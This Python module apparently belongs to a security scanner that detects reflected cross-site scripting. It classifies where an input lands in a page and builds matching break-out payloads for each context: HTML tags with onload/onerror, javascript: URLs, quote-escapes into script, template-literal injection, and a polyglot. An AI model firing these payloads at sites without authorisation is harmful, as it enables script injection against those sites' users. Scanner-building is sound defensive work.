"""Context-aware reflected-XSS payloads.

The old approach sent one HTML-element-context payload (``"><svg …>``) and asked
whether it survived verbatim. That only detects a reflection landing in HTML *text*.
A value reflected inside an attribute, a JavaScript string literal, a URL attribute,
a CSS block, or an HTML comment needs a *different* break-out, and the old check
correctly refused to flag any of them — so the whole class was a coverage hole.

The method here mirrors how a human tests XSS:

  1. Send a **benign alphanumeric marker** — no metacharacters, so nothing is encoded
     and the app reveals exactly where our input lands.
  2. **Classify the context** at each place the marker reflects (HTML text, quoted or
     unquoted attribute, JS string, JS block, URL attribute, CSS, comment).
  3. Send the **one break-out that escapes that context**, and prove the escape by
     checking that the character which *does* the escaping — the closing quote, the
     ``<``, the ``-->`` — survived **unencoded**. An app that entity-encodes that one
     character is doing its job and is never flagged.

Keeping false positives at zero rests on step 3 being structural, not "the token
appeared". The token appearing proves reflection; only the escaping character
surviving proves the reflection is *exploitable*.

No payload here is ever sent to the target by this module — it only builds strings
and reads bodies. The check drives the scope-guarded prober.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from enum import StrEnum

#: Attributes whose value is a URL; a ``javascript:`` value in one is executable.
_URL_ATTRS = frozenset(
    {"href", "src", "action", "formaction", "data", "poster", "xlink:href"}
)


class Context(StrEnum):
    HTML_TEXT = "html_text"
    ATTR_DOUBLE_QUOTED = "attr_double_quoted"
    ATTR_SINGLE_QUOTED = "attr_single_quoted"
    ATTR_UNQUOTED = "attr_unquoted"
    URL_ATTR = "url_attr"  # value of href/src/... starting at the reflection
    JS_STRING_DOUBLE = "js_string_double"
    JS_STRING_SINGLE = "js_string_single"
    JS_TEMPLATE = "js_template"
    JS_BLOCK = "js_block"
    CSS = "css"
    HTML_COMMENT = "html_comment"


@dataclass(frozen=True)
class Reflection:
    """One place the marker landed, and the context it landed in."""

    index: int
    context: Context
    attr_name: str | None = None
    at_value_start: bool = False
    quote: str | None = None  # the attribute's opening quote, for value-start anchoring


@dataclass(frozen=True)
class Breakout:
    """A payload that escapes a context, and the proof its escape survived.

    ``proof`` is the exact substring that must appear **verbatim** in the response
    for the break-out to have worked. It always contains the character that performs
    the escape, so an app which encodes that character produces no match.
    """

    payload: str
    proof: str
    #: Where in ``proof`` the reflected value begins: 0, except for a ``javascript:``
    #: URL, whose proof starts with the attribute's opening quote.
    anchor: int = 0


def find_reflections(body: str, token: str) -> list[Reflection]:
    """Every place ``token`` reflects, classified by context. Distinct contexts
    only — a token echoed ten times in HTML text is one thing to break out of."""
    reflections: list[Reflection] = []
    seen: set[tuple[Context, str | None]] = set()
    start = 0
    while True:
        idx = body.find(token, start)
        if idx < 0:
            break
        start = idx + len(token)
        reflection = _classify(body, idx, token)
        key = (reflection.context, reflection.attr_name)
        if key not in seen:
            seen.add(key)
            reflections.append(reflection)
    return reflections


def _classify(body: str, idx: int, token: str) -> Reflection:
    prefix = body[:idx]

    script_open = _open_rawtext(prefix, "script")
    if script_open is not None:
        return _js_reflection(prefix, script_open, idx)

    if _open_rawtext(prefix, "style") is not None:
        return Reflection(idx, Context.CSS)

    if _in_comment(prefix):
        return Reflection(idx, Context.HTML_COMMENT)

    last_lt = prefix.rfind("<")
    last_gt = prefix.rfind(">")
    if last_lt > last_gt:  # an unclosed tag: we are among its attributes
        return _attr_reflection(body, prefix, last_lt, idx, token)

    return Reflection(idx, Context.HTML_TEXT)


def _open_rawtext(prefix: str, tag: str) -> int | None:
    """Position of the ``<tag`` we are currently inside, or None.

    ``<script>`` and ``<style>`` are raw-text elements: nothing inside them is parsed
    as HTML until the matching close tag, so their content has to be recognised
    before any tag/attribute analysis or we would misread JS as markup.
    """
    low = prefix.lower()
    open_pos = low.rfind("<" + tag)
    if open_pos == -1:
        return None
    after = low[open_pos + 1 + len(tag) : open_pos + 2 + len(tag)]
    if after and after not in {" ", ">", "\t", "\n", "/"}:
        return None  # e.g. "<scripting" is not "<script"
    close_pos = low.rfind("</" + tag)
    if close_pos > open_pos:
        return None  # the element already closed before the reflection
    return open_pos


def _js_reflection(prefix: str, script_open: int, idx: int) -> Reflection:
    """Sub-classify a reflection inside <script>: which string, or bare code."""
    content_start = prefix.find(">", script_open)
    content = prefix[content_start + 1 :] if content_start != -1 else ""
    quote = _js_string_state(content)
    if quote == '"':
        return Reflection(idx, Context.JS_STRING_DOUBLE)
    if quote == "'":
        return Reflection(idx, Context.JS_STRING_SINGLE)
    if quote == "`":
        return Reflection(idx, Context.JS_TEMPLATE)
    return Reflection(idx, Context.JS_BLOCK)


def _js_string_state(content: str) -> str | None:
    """Which string delimiter is open at the end of ``content`` (``\"``/``'``/`` ` ``),
    or None. Honours backslash escaping and skips // and /* */ comments crudely."""
    quote: str | None = None
    i = 0
    n = len(content)
    while i < n:
        ch = content[i]
        if quote:
            if ch == "\\":
                i += 2
                continue
            if ch == quote:
                quote = None
        elif ch in ('"', "'", "`"):
            quote = ch
        elif ch == "/" and i + 1 < n and content[i + 1] == "/":
            nl = content.find("\n", i)
            if nl == -1:
                return quote
            i = nl
        elif ch == "/" and i + 1 < n and content[i + 1] == "*":
            end = content.find("*/", i)
            if end == -1:
                return quote
            i = end + 1
        i += 1
    return quote


def _in_comment(prefix: str) -> bool:
    open_pos = prefix.rfind("<!--")
    return open_pos != -1 and prefix.find("-->", open_pos) == -1


_ATTR_NAME = re.compile(r"([a-zA-Z_:][\w:.-]*)\s*=\s*$")


def _attr_reflection(body: str, prefix: str, tag_lt: int, idx: int, token: str) -> Reflection:
    """Classify a reflection sitting inside a tag's attribute area."""
    tag_part = prefix[tag_lt:]
    quote = _attr_quote_state(tag_part)

    # The attribute name is whatever precedes the ``=`` (and optional quote) that
    # opened this value.
    head = tag_part
    if quote:
        head = tag_part[: tag_part.rfind(quote)]
    name_match = _ATTR_NAME.search(head.rstrip(quote or ""))
    attr_name = name_match.group(1).lower() if name_match else None

    # Does our value start exactly at the reflection? (needed for javascript: URLs)
    value_prefix = tag_part[tag_part.rfind(quote) + 1 :] if quote else ""
    at_value_start = quote is not None and value_prefix.strip() == ""

    if attr_name in _URL_ATTRS and at_value_start:
        return Reflection(idx, Context.URL_ATTR, attr_name, True, quote)
    if quote == '"':
        return Reflection(idx, Context.ATTR_DOUBLE_QUOTED, attr_name, at_value_start, quote)
    if quote == "'":
        return Reflection(idx, Context.ATTR_SINGLE_QUOTED, attr_name, at_value_start, quote)
    return Reflection(idx, Context.ATTR_UNQUOTED, attr_name)


def _attr_quote_state(tag_part: str) -> str | None:
    """Which attribute-value quote is open at the end of ``tag_part``, or None."""
    quote: str | None = None
    for ch in tag_part:
        if quote:
            if ch == quote:
                quote = None
        elif ch in ('"', "'"):
            quote = ch
    return quote


# --- break-out payloads, one primary + one structurally distinct verifier each ----

_TAG_A = "<svg onload=alert(1)>"
_TAG_B = "<img src=x onerror=alert(1)>"


def breakouts(reflection: Reflection, token: str) -> list[Breakout]:
    """Two break-outs for a context: a primary and a structurally different verifier.

    Requiring two independent break-outs (different tokens, different injected tags)
    to both survive is the false-positive control: a single fluke, or a page that
    happens to contain ``<svg`` already, cannot satisfy both.
    """
    ctx = reflection.context

    if ctx is Context.HTML_TEXT:
        return [
            Breakout(f"{token}{_TAG_A}", f"{token}{_TAG_A}"),
            Breakout(f"{token}{_TAG_B}", f"{token}{_TAG_B}"),
        ]
    if ctx is Context.ATTR_DOUBLE_QUOTED:
        return [
            Breakout(f'{token}">{_TAG_A}', f'{token}">{_TAG_A}'),
            Breakout(f'{token}">{_TAG_B}', f'{token}">{_TAG_B}'),
        ]
    if ctx is Context.ATTR_SINGLE_QUOTED:
        return [
            Breakout(f"{token}'>{_TAG_A}", f"{token}'>{_TAG_A}"),
            Breakout(f"{token}'>{_TAG_B}", f"{token}'>{_TAG_B}"),
        ]
    if ctx is Context.ATTR_UNQUOTED:
        return [
            Breakout(f"{token}>{_TAG_A}", f"{token}>{_TAG_A}"),
            Breakout(f"{token}>{_TAG_B}", f"{token}>{_TAG_B}"),
        ]
    if ctx is Context.URL_ATTR:
        # A javascript: value is executable on interaction. The proof anchors the
        # scheme to the attribute's opening quote, so a defence that prefixes a path
        # (``/javascript:…``) or url-encodes the colon does not match — only a value
        # that genuinely *starts* with the live scheme does.
        q = reflection.quote or ""
        return [
            Breakout(f"javascript:alert(1)//{token}", f"{q}javascript:alert(1)//{token}",
                     len(q)),
            Breakout(
                f"javascript:confirm(1)//{token}", f"{q}javascript:confirm(1)//{token}",
                len(q),
            ),
        ]
    if ctx is Context.JS_STRING_DOUBLE:
        # The closing quote surviving *unescaped* breaks the string into code.
        return [
            Breakout(f'{token}";alert(1);//', f'{token}";alert(1)'),
            Breakout(f'{token}";confirm(1);//', f'{token}";confirm(1)'),
        ]
    if ctx is Context.JS_STRING_SINGLE:
        return [
            Breakout(f"{token}';alert(1);//", f"{token}';alert(1)"),
            Breakout(f"{token}';confirm(1);//", f"{token}';confirm(1)"),
        ]
    if ctx is Context.JS_TEMPLATE:
        # ``${…}`` executes inside a template literal without closing the backtick.
        return [
            Breakout(f"{token}${{alert(1)}}", f"{token}${{alert(1)}}"),
            Breakout(f"{token}${{confirm(1)}}", f"{token}${{confirm(1)}}"),
        ]
    if ctx is Context.JS_BLOCK:
        # Reflected directly into executable code; a statement separator we control
        # surviving is the proof.
        return [
            Breakout(f"{token};alert(1);//", f"{token};alert(1)"),
            Breakout(f"{token};confirm(1);//", f"{token};confirm(1)"),
        ]
    if ctx is Context.CSS:
        return [
            Breakout(f"{token}</style>{_TAG_A}", f"{token}</style>{_TAG_A}"),
            Breakout(f"{token}</style>{_TAG_B}", f"{token}</style>{_TAG_B}"),
        ]
    # HTML_COMMENT
    return [
        Breakout(f"{token}-->{_TAG_A}", f"{token}-->{_TAG_A}"),
        Breakout(f"{token}-->{_TAG_B}", f"{token}-->{_TAG_B}"),
    ]


def context_at(body: str, index: int) -> Context:
    """The context a value reflected at ``index`` sits in. It depends only on what
    precedes it, so a payload cannot change the context of its own start."""
    return _classify(body, index, "").context


def _survives(body: str, proof: str, anchor: int, contexts: frozenset[Context] | None) -> bool:
    start = 0
    while (idx := body.find(proof, start)) >= 0:
        if contexts is None or context_at(body, idx + anchor) in contexts:
            return True
        start = idx + 1
    return False


def broke_out(breakout: Breakout, body: str, context: Context | None = None) -> bool:
    """Did this break-out's escape survive verbatim? The single FP gate.

    With ``context``, it must survive *in that context*: the escape for an attribute
    proves nothing when the page also echoes the value raw into a JSON blob, a comment
    or a different element, and an HTML-text escape proves nothing inside a
    ``<style>`` block. Without one, anywhere in the body counts.
    """
    contexts = None if context is None else frozenset({context})
    return _survives(body, breakout.proof, breakout.anchor, contexts)


#: A single payload that escapes the most common contexts at once — HTML text, and
#: both quoted attribute flavours. Used where the sink context is unknown at
#: injection time (stored XSS sprays before it knows where the value surfaces).
def polyglot(token: str) -> str:
    return f"{token}\"'>{_TAG_A}"


#: Where the polyglot's ``"'>`` really ends the context and its tag is parsed as
#: markup. Inside a comment, a ``<style>`` or a ``<script>`` the same bytes are inert.
POLYGLOT_CONTEXTS = frozenset({
    Context.HTML_TEXT, Context.ATTR_DOUBLE_QUOTED, Context.ATTR_SINGLE_QUOTED,
    Context.ATTR_UNQUOTED, Context.URL_ATTR,
})


def polyglot_broke_out(token: str, body: str) -> bool:
    """The polyglot escaped a context if its tag survived past our quotes, at a place
    where that ends the context: HTML text or an attribute.

    Requires the injected tag to appear immediately after the token and the break
    characters — so an app that encoded them shows ``&quot;&#39;&gt;`` and does not
    match.
    """
    return _survives(body, polyglot(token), 0, POLYGLOT_CONTEXTS)
